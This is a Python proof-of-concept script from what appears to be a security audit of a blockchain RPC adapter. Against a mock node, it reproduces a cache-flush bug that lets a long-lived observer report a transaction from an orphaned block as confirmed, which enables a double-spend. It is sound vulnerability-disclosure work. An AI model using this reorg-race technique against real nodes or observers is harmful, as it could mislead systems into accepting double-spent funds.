#!/usr/bin/env python3
"""PoC ADP-06 — a tx that only ever existed in an ORPHANED block is reported `confirmed` by a long-lived
observer: `pre_effect_recheck` does not flush caches after an inconsistent bracket, and `_sample_tip`'s
"linear tip advance" shortcut keeps cache entries learned at heights ABOVE the previously sampled tip.

Slice: tools/nc_rpc_adapter.py `_sample_tip` (linear_ext branch), `_get_raw_tx` (cached path),
`_active_confirmed_height` (`_hdr_cache`, `_active_hash_by_height`), `pre_effect_recheck` (no
`_invalidate_caches()` on `recheck_consistent == False`; `build_chain_view` does flush at line 1589).

Interleaving (every answer is what a real nc28.0 node with txindex returns at that instant):
  t0  tip = (H, A). View V0 built; anchor tx M is in the mempool.
  t1  pre_effect_recheck starts: tip sample (H, A); `getrawmempool` -> [M].
  t2  block X (height H+1) confirms M. `getrawtransaction M` -> blockhash X, confirmations 1;
      `getblockheader X` -> height H+1, confirmations 1; `getblockhash(H+1)` -> X.   [all cached]
  t3  1-block reorg: X is replaced by Y (contains M', a double-spend of M's input) and Z extends Y.
  t4  recheck closing sample: tip = (H+2, Z). `getblockhash(H) == A`  => "linear advance" => caches KEPT,
      including `_active_hash_by_height[H+1] = X`, the header of X and M's tx record.
      The recheck itself is correctly voided (CHAIN_OBSERVATION_VOID) — but the caches are now poisoned.
  t5  the caller rebuilds the view on the same observer: tip (H+2, Z) == last tip, no flush. `_get_raw_tx(M)`
      trusts the cache: M is "confirmed at H+1 in block X", bracket consistent, observation accepted.

Control: a fresh observer on the very same node state does not report M at all (the node says
`blockhash = X, confirmations = 0`, `getblockheader X -> confirmations -1`, `getblockhash(H+1) = Y`).

Reachability / honesty note: this needs a 1-block reorg plus one more block to land INSIDE one
`pre_effect_recheck` (seconds). Attacker = someone who can orphan a block (hash power) or a natural stale
block; it is a narrow race, hence LOW — but once hit, the false confirmation persists (and "deepens") for as
long as the tip only advances linearly.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

from adapter_poc_kit import MockNode, banner, coin_tx, k, observer, sl, spend_p2wpkh, sv, tx_json, verifier  # noqa: E402


def main() -> int:
    banner("ADP-06  orphaned-block tx reported confirmed after an inconsistent pre_effect_recheck (stale 'linear advance' caches)")
    node = MockNode(start_height=200)
    sk, pk = k.key("adp06-attacker")
    spk = k.p2wpkh_spk(pk)
    coin = coin_tx(spk)
    node.mine([coin])
    node.mine([])
    H = node.tip["height"]
    # M: anchor tx carrying an SLNK frame; M': conflicting spend of the same coin (no frame)
    m_raw = spend_p2wpkh(coin, 0, sk, pk, [(0, sl.encode_opreturn(0x07, "5a" * 32)), (4_000_000, spk)])
    m2_raw = spend_p2wpkh(coin, 0, sk, pk, [(4_500_000, spk)])
    m_txid = tx_json(m_raw)["txid"]
    node.broadcast(m_raw)

    obs = observer(node)                                        # long-lived Tier-1 observer
    hint = [{"anchor_txid": m_txid}]
    v0 = obs.build_chain_view(wire_objects=hint)
    print(f"t0  tip=({H}, {node.tip['hash'][:12]}..)  V0: M in_mempool={v0['txs'][m_txid]['in_mempool']} confirmed_height={v0['txs'][m_txid].get('confirmed_height')}")

    state = {"gbi": 0, "x_hash": None}

    def after_mempool_snapshot(n: MockNode):
        snap = list(n.mempool)
        if state["x_hash"] is None:
            state["x_hash"] = n.mine([m_raw], salt="X")["hash"]            # t2: X confirms M
        return snap

    def before_closing_sample(n: MockNode):
        state["gbi"] += 1
        if state["gbi"] == 2:                                               # t3: reorg just before the closing tip read
            n.disconnect_tip()                                              #     X orphaned (M conflicts with M' -> not re-accepted)
            n.mine([m2_raw], salt="Y")
            n.mine([], salt="Z")
        return NotImplemented

    node.hooks["getrawmempool"] = after_mempool_snapshot
    node.hooks["getblockchaininfo"] = before_closing_sample
    v1 = obs.pre_effect_recheck(v0, [])
    node.hooks.clear()
    v = verifier()
    x_hash = state["x_hash"]
    print(f"t4  recheck closed at tip=({node.tip['height']}, {node.tip['hash'][:12]}..): consistent={v1['observation_bracket']['consistent']} "
          f"-> {v.check_chain_observation(sv.ChainView(v1))}   (correctly voided)")
    print(f"    node truth now: getblockhash({H + 1})={node._rpc('getblockhash', H + 1)[:12]}..  X={x_hash[:12]}.. "
          f"getblockheader(X).confirmations={node._rpc('getblockheader', x_hash)['confirmations']}  "
          f"getrawtransaction(M).confirmations={node._rpc('getrawtransaction', m_txid, True)['confirmations']}  M in mempool={m_txid in node.mempool}")

    # t5: rebuild on the SAME observer
    v2 = obs.build_chain_view(wire_objects=hint)
    ch2 = sv.ChainView(v2)
    obs_err2 = v.check_chain_observation(ch2)
    m_view = v2["txs"].get(m_txid, {})
    dec = v._decode_opreturn_tx(ch2.get_tx(m_txid), expected_action="0x07")
    print(f"t5  SAME observer rebuild: bracket consistent={v2['observation_bracket']['consistent']} check_chain_observation={obs_err2}")
    print(f"    M -> confirmed_height={m_view.get('confirmed_height')} block_hash={str(m_view.get('block_hash'))[:12]}.. "
          f"blocks[X]={v2['blocks'].get(x_hash)}  verifier decodes confirmed 0x07 frame: {dec is not None}")

    # persistence across further linear tip advances
    for _ in range(5):
        node.mine([])
    v3 = obs.build_chain_view(wire_objects=hint)
    m3 = v3["txs"].get(m_txid, {})
    depth3 = v3["tip_height"] - m3["confirmed_height"] + 1 if "confirmed_height" in m3 else None
    print(f"t6  5 blocks later, same observer: M confirmed_height={m3.get('confirmed_height')} apparent depth={depth3} "
          f"check_chain_observation={v.check_chain_observation(sv.ChainView(v3))}")

    # control: fresh observer, same node state
    vc = observer(node).build_chain_view(wire_objects=hint)
    print(f"[control] FRESH observer on the same node state: M in view={m_txid in vc['txs']}  blocks[X] present={x_hash in vc['blocks']} "
          f"check_chain_observation={v.check_chain_observation(sv.ChainView(vc))}")

    bug = (
        v1["observation_bracket"]["consistent"] is False
        and obs_err2 is None and v2["observation_bracket"]["consistent"] is True
        and m_view.get("confirmed_height") == H + 1 and m_view.get("block_hash") == x_hash
        and v2["blocks"].get(x_hash) == H + 1 and dec is not None
        and node._rpc("getblockhash", H + 1) != x_hash
        and depth3 == 7
        and m_txid not in vc["txs"] and x_hash not in vc["blocks"]
    )
    print()
    if bug:
        print("[CONFIRMED] ADP-06: after a reorg inside pre_effect_recheck the observer keeps the orphaned block X as "
              "active at H+1 and reports M (present only in X, double-spent on the active chain) as confirmed; a fresh "
              "observer on the same node does not.")
        return 0
    print("[NOT REPRODUCED] ADP-06")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
